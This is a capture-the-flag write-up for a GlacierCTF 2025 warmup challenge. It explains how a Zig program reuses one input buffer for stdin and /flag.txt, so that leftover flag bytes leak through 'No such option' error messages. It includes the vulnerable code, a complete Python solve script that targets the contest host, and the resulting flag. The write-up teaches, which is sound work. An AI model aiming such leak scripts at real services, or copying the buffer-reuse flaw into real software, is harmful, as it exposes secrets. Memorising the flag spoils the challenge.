# Write-up_GlacierCTF 2025 Pwn Writergate Warmup

This is a nice intro pwn challenge: you don’t need ROP, ASLR bypass, or shellcode.  
You “only” need to understand how I/O buffers work and how a small refactor can leak a secret.

We’ll walk through:
- what the program does,
- where the bug is,
- how that bug leaks the flag byte‑by‑byte,
- and a full solve script you can reuse.

---

## 1. Challenge Overview

- Binary: `challenge` (written in Zig, using libsodium).
- File with the flag: `/flag.txt` (absolute path).
- Menu options:
  - `1 - frame`: prints your quote inside a frame.
  - `2 - truth`: prints a fixed sentence.
  - `3 - claim`: “encrypts” `/flag.txt` and streams the ciphertext.

Remote instance (from the CTF):
- `HOST = challs.glacierctf.com`
- `PORT = 13376`

You can connect with:
```bash
nc challs.glacierctf.com 13376
```

You will see a menu like:
```text
╒═══════════╕
│   menu    │
│           │
│ 1 - frame │
│ 2 - truth │
│ 3 - claim │
╘═══════════╛

option>
```

---

## 2. Reading the Source (Zig)

The core of the program is in `main.zig`. The important parts are:

- Three fixed‑size buffers:
  - `read_buffer` – used for **stdin** (user input).
  - `encryptor_buffer` – used internally by the encryptor.
  - `write_buffer` – used for **stdout** (output).
- Input/output setup:
  - `stdin` is created as `File.stdin().reader(&read_buffer)`.
  - `stdout` is created as `File.stdout().writer(&write_buffer)`.
- Main loop: reads a single byte (the menu choice) and switches on it:
  - `'1'` → asks for a quote and frames it.
  - `'2'` → prints a proverb.
  - `'3'` → reads `/flag.txt` and encrypts it.
  - Anything else → prints `No such option \x..`.

The interesting part is option 3:

```zig
const ff = try std.fs.openFileAbsolute("/flag.txt", .{ .mode = .read_only });
var file_reader = ff.reader(&read_buffer); // <-- same buffer as stdin

var encryptor = try Encrypt.init(&crypt_state, &file_reader.interface, &encryptor_buffer);
_ = try encryptor.interface.streamRemaining(&stdout.interface);
```

Notice that `file_reader` is also using `&read_buffer`, which was already in use for standard input.

---

## 3. What’s the Bug?

**Short version:**  
The program **reuses the same buffer** (`read_buffer`) for:
- reading user input from stdin, and
- reading the flag from `/flag.txt`.

After encrypting `/flag.txt`, the plaintext flag bytes have been read through `read_buffer`. When the function for option 3 ends, the program goes back to the menu loop, but **the buffer contents are still there**.

In the main loop:

```zig
while (true) {
    switch (try stdin.interface.takeInt(u8, .big)) {
        ...
        else => |c| try stdout.interface.print("No such option \\x{x}\n", .{c}),
    }
}
```

- `takeInt(u8, .big)` reads one byte at a time.
- After option 3 finishes, there is no more user input from us.
- Instead, the code will start reading whatever bytes are left in `read_buffer`.
- Those bytes are the **flag characters** that were read from `/flag.txt`.
- Each of those bytes is treated as a menu “choice”.
- Since they’re not `'1'`, `'2'`, `'3'`, or `'\n'`, they hit the `else` branch:

```text
No such option \x67
No such option \x63
No such option \x74
...
```

Each line leaks one byte of the flag as a two‑digit hex value.

---

## 4. Exploitation Strategy

Goal: **trigger option 3 once**, then let the program keep reading and printing the leftover bytes from the buffer.

We need to:
1. Connect to the service.
2. Choose option `3`.
3. Give it some extra input so it finishes whatever it expects from stdin and returns to the menu loop.
4. Collect all the `No such option \x..` lines.
5. Convert those hex values back to characters to reconstruct the flag.

Why do we send a long line of `A`s after the `3`?
- It just ensures the program reads enough from stdin so that option 3 can complete and the menu loop resumes.

Example manual interaction:

```text
option> 3
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
<encrypted output...>
No such option \x67
No such option \x63
No such option \x74
...
```

Collecting and decoding the hex bytes gives the flag:

```text
gctf{FreeRoundOfFlagsInHonorOfRefactoringBugsLeftUnnoticed}
```

---

## 5. Solve Script (Python)

Here is a simple solve script using only the Python standard library.  
It connects to the remote service, triggers option 3, collects the leak, and prints the flag.

Save this as `solve.py` in the same directory as the binary:

```python
#!/usr/bin/env python3

import re
import socket


HOST = "challs.glacierctf.com"  # change to "localhost" for local testing
PORT = 13376
PAD = b"A" * 200                 # dummy input after choosing option 3


def main() -> None:
    # 1) Connect to the remote service
    with socket.create_connection((HOST, PORT)) as s:
        # Read the initial menu (not strictly needed, but nice for debugging)
        banner = s.recv(1024)
        print(banner.decode("latin1", errors="ignore"))

        # 2) Send "3" to choose the claim option, then a long line of 'A's
        payload = b"3\n" + PAD + b"\n"
        s.sendall(payload)

        # 3) Read everything the server sends back
        data = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk

    # Optional: print the raw server output so you can see the leak
    print(data.decode("latin1", errors="ignore"))

    # 4) Extract the leaked bytes from lines like "No such option \x67"
    text = data.decode("latin1", errors="ignore")
    leaked_bytes = [
        int(m.group(1), 16)
        for m in re.finditer(r"No such option \\x([0-9a-fA-F]{2})", text)
    ]

    flag = bytes(leaked_bytes)
    print("Flag:", flag.decode(errors="ignore"))


if __name__ == "__main__":
    main()
```

Usage:

```bash
python3 solve.py
```

If you are running the challenge locally and have set up `/flag.txt`, change `HOST` and `PORT` at the top.

---

## 6. Key Takeaways for New Players

- **Never reuse sensitive buffers for untrusted data.**  
  The same memory was used for reading the flag and for reading user input.

- **“Weird” error messages can be an oracle.**  
  The `No such option \x..` message directly showed us the flag bytes.

- **You don’t always need complex exploits.**  
  Sometimes a logic/implementation mistake is enough to leak the flag.

- **Read the source when you can.**  
  Being able to trace where buffers are allocated and reused is a powerful skill for pwn challenges.

That’s it – a small but realistic example of how a harmless‑looking refactor (sharing a buffer) can completely break security.
